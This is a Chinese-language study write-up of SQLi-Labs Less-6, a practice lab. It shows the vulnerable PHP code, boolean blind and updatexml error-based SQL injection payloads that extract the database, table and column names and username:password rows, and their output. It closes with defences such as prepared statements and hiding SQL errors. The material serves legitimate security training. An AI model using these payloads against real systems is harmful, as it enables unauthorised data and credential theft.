# SQLi-Labs Less-6 双引号盲注 通关笔记

> Less-6 = **Less-5 的方法** + **Less-4 的闭合**。
>
> 没有回显位，只能用盲注或报错注入；闭合符换成双引号。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-6 (Double Injection - Double Quotes - String) |
| 地址 | `http://localhost/sqli-labs/Less-6/` |
| 参数 | `id`（GET） |
| 类型 | 字符型 + **双引号** + **无回显位** |
| 目标 | 在没有回显的情况下，把数据问出来 |

---

## 二、它和哪两关像

```
Less-6  =  Less-5 的"注入方法"
          +
          Less-4 的"闭合方式"
```

| | Less-4 | Less-5 | **Less-6** |
| --- | --- | --- | --- |
| 闭合 | `")` | `'` | **`"`** |
| 有回显位 | 有 | 无 | **无** |
| 方法 | union | 盲注 | **盲注 / 报错** |

**所以这两关的功夫都能直接用上。**

---

## 三、后台代码

```php
$id=$_GET['id'];
$id = '"'.$id.'"';                                 // 加双引号
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1"; // 拼进去
$result=mysqli_query($con1, $sql);
$row=mysqli_fetch_array($result, MYSQLI_BOTH);

if($row){
    echo 'You are in...........';       // 只有固定文字
}else{
    print_r(mysqli_error($con1));       // 或者报错
}
```

**等价于：**

```sql
SELECT * FROM users WHERE id="$id" LIMIT 0,1
```

**两个特点同时存在：**

1. 双引号包裹（闭合要 `"`）
2. 没有 `echo $row[...]`（没有回显位）

---

## 四、我的解题步骤

### 步骤 1：判断闭合

| 测试 | 结果 |
| --- | --- |
| `?id=1` | `You are in` |
| `?id=1'` | `You are in`（**不报错**） |
| `?id=1"` | 报错 |
| `?id=1" --+` | `You are in` |

**判定：闭合符是 `"`。**

**注意：单引号不报错，是这一关最容易误判的点。**

### 步骤 2：确认盲注成立

```
?id=1" and 1=1 --+   →  You are in   （真）
?id=1" and 1=2 --+   →  空白          （假）
```

### 步骤 3：确认没有回显位

```
?id=-1" union select 1,2,3 --+
```

页面只显示 `You are in`，看不到 `1`、`2`、`3`。

**union 执行了，但数据被丢弃。**

---

## 五、方法一：布尔盲注

### 5.1 问库名长度

```
?id=1" and length(database())=8 --+   →  You are in   （真）
?id=1" and length(database())=9 --+   →  空白          （假）
```

**实测：长度 = 8。**

### 5.2 问库名每一位

```
?id=1" and ascii(substr(database(),1,1))=115 --+   →  真  （s）
?id=1" and ascii(substr(database(),2,1))=101 --+   →  真  （e）
```

**继续问第 3~8 位，得到 `security`。**

### 5.3 后续阶段

| 阶段 | 问法 |
| --- | --- |
| 表名长度 | `length((select group_concat(table_name) from information_schema.tables where table_schema=database()))=29` |
| 表名每一位 | `ascii(substr((select group_concat(table_name) ...),1,1))=101` |
| 字段名 | 同上，换成 `columns` |
| 数据 | 同上，换成 `from users` |

**结构完全照搬，只换目标。**

---

## 六、方法二：报错注入（推荐）

### 6.1 为什么这关能用报错注入

页面在 `else` 分支里会执行：

```php
print_r(mysqli_error($con1));
```

**SQL 报错时，错误信息会打印到页面上。**

**这就是第二个"出口"。**

### 6.2 爆库名

```
?id=1" and updatexml(1,concat(0x7e,database(),0x7e),1) --+
```

实测返回：

```
XPATH syntax error: '~security~'
```

### 6.3 爆表名

```
?id=1" and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) --+
```

实测返回：

```
XPATH syntax error: '~emails,referers,uagents,users~'
```

### 6.4 爆字段名

```
?id=1" and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) --+
```

实测返回：

```
XPATH syntax error: '~id,username,password~'
```

### 6.5 取数据

```
?id=1" and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) --+
```

实测返回：

```
XPATH syntax error: '~Dumb:Dumb~'
```

**改 `limit 0,1` → `limit 1,1` → `limit 2,1`，一条条取。**

### 6.6 为什么用 `limit` 而不是 `group_concat`

`updatexml` 的报错**最多显示 32 个字符**，`group_concat` 拖全表会被截断。

**所以报错注入取数据要一条一条来。**

---

## 七、原理分析

### 7.1 为什么单引号不报错

```sql
-- 输入 1'
WHERE id="1'"
         └─┬─┘
      完整字符串 "1'"
```

**单引号落在双引号内部，只是普通字符。**

然后 MySQL 隐式类型转换：

```
"1'"  →  1
```

**所以照样查到 Dumb。**

### 7.2 为什么双引号报错

```sql
-- 输入 1"
WHERE id="1""
         ↑↑
     两个双引号撞了
```

### 7.3 为什么 union 失效

```sql
WHERE id="-1" UNION SELECT 1,2,3 --+"
```

**这条 SQL 能执行，返回 `1,2,3`。**

但 PHP 只做了：

```php
if($row){ echo 'You are in'; }
```

**只判断"有没有行"，不打印行的内容。**

### 7.4 两个出口

| 出口 | 每次传多少 | 方法 |
| --- | --- | --- |
| `You are in`（有无） | 1 比特 | 布尔盲注 |
| `mysqli_error()` | 32 字符 | 报错注入 |

---

## 八、六关全面对比

### 8.1 一览表

| | L1 | L2 | L3 | L4 | L5 | **L6** |
| --- | --- | --- | --- | --- | --- | --- |
| 闭合 | `'` | 无 | `')` | `")` | `'` | **`"`** |
| 回显位 | 有 | 有 | 有 | 有 | **无** | **无** |
| 方法 | union | union | union | union | 盲注 | **盲注** |
| 判断信号 | `'` 报错 | `--+` 单独正常 | `')` 恢复 | `"` 报错 | `'` 报错 | **`"` 报错** |

### 8.2 两条变化线

```
闭合方式在变：
  L1: '  →  L2: 无  →  L3: ')  →  L4: ")

回显位在变：
  L1~L4: 有  →  L5~L6: 没有
```

**L6 是两条线的交叉点：`"` 闭合 + 无回显。**

### 8.3 payload 对照

| 关卡 | 第一个有效 payload |
| --- | --- |
| L1 | `?id=-1' union select 1,2,3 --+` |
| L2 | `?id=-1 union select 1,2,3 --+` |
| L3 | `?id=-1') union select 1,2,3 --+` |
| L4 | `?id=-1") union select 1,2,3 --+` |
| L5 | `?id=1' and 1=1 --+` |
| **L6** | **`?id=1" and 1=1 --+`** |

### 8.4 一句话记六关

| 关卡 | 特点 |
| --- | --- |
| L1 | 就一个单引号 |
| L2 | 没有引号（数字型） |
| L3 | 单引号 + 括号 |
| L4 | 双引号 + 括号 |
| L5 | 没回显，闭合还是 `'` |
| **L6** | **没回显，闭合换成 `"`** |

---

## 九、知识点与笔记

### 9.1 双引号 vs 单引号

| | 单引号包裹 | 双引号包裹 |
| --- | --- | --- |
| 判断 payload | `'` | `"` |
| 单引号会报错吗 | ✅ 会 | ❌ 不会 |
| 双引号会报错吗 | ❌ 不会 | ✅ 会 |

**所以两种都要试。**

### 9.2 无回显时的三条路

| 条件 | 方法 |
| --- | --- |
| 有报错 | 报错注入（快） |
| 只有对/错 | 布尔盲注（慢） |
| 什么都没有 | 时间盲注（更慢） |

**L6 属于第一种。**

### 9.3 `updatexml` 的用法

```sql
updatexml(XML文档, XPath表达式, 新值)
```

**第二个参数不是合法 XPath → 报错 → 把内容打印出来。**

```sql
updatexml(1, concat(0x7e, 数据, 0x7e), 1)
```

**用 `~`（0x7e）包住数据，方便在报错里辨认。**

### 9.4 32 字符限制

| 函数 | 最大显示 |
| --- | --- |
| `updatexml()` | 32 字符 |
| `extractvalue()` | 32 字符 |

**超过会被截断，所以取数据要用 `limit`。**

### 9.5 判断闭合的完整流程

```
输入 '
 ├─ 报错
 │   ├─ ' --+ 恢复       → 单引号（L1）
 │   ├─ ') --+ 恢复      → 单引号+括号（L3）
 │   └─ 都不恢复，--+ 正常 → 数字型（L2）
 │
 └─ 不报错
     ├─ " 报错
     │   ├─ " --+ 恢复    → 双引号（L6）
     │   └─ ") --+ 恢复   → 双引号+括号（L4）
     └─ " 也不报错        → 可能被过滤
```

---

## 十、防御怎么写

### 10.1 关掉报错（这一关的关键）

```php
// php.ini
display_errors = Off
```

**报错注入完全依赖"页面打印 SQL 错误"。**

**关掉它，报错注入立刻失效。**

### 10.2 预编译（根本解）

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

### 10.3 统一错误页

```php
try {
    $result = $mysqli->query($sql);
} catch (Exception $e) {
    error_log($e->getMessage());       // 记到日志
    echo "系统繁忙，请稍后再试";        // 页面不显示细节
}
```

### 10.4 盲注也要防

即使没有回显，盲注仍然能"问出答案"。

| 手段 | 作用 |
| --- | --- |
| 预编译 | 从根上堵住 |
| 关闭报错 | 让报错注入失效 |
| 请求限流 | 让几十万次盲注请求变慢 |
| WAF | 拦 `and` `substr` `ascii` 关键词 |

---

## 十一、总结

### 本关要点

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"` |
| 回显 | 无 |
| 方法 | 布尔盲注 / 报错注入 |
| 关键坑 | 单引号不报错，别误判 |
| 报错注入 | `updatexml(1,concat(0x7e,数据,0x7e),1)` |

### 一句话

> **Less-6 是 Less-5 换了引号。**
>
> **判断闭合看双引号，取数据靠盲注或报错。**

### 六关总表

| 关卡 | 闭合 | 回显 | 方法 |
| --- | --- | --- | --- |
| L1 | `'` | 有 | union |
| L2 | 无 | 有 | union |
| L3 | `')` | 有 | union |
| L4 | `")` | 有 | union |
| L5 | `'` | 无 | 盲注 |
| **L6** | **`"`** | **无** | **盲注** |

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [sqli-labs php7 兼容版](https://github.com/happygongzhuo/sqli-labs-php7)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [MySQL: XML 函数](https://dev.mysql.com/doc/refman/8.0/en/xml-functions.html)
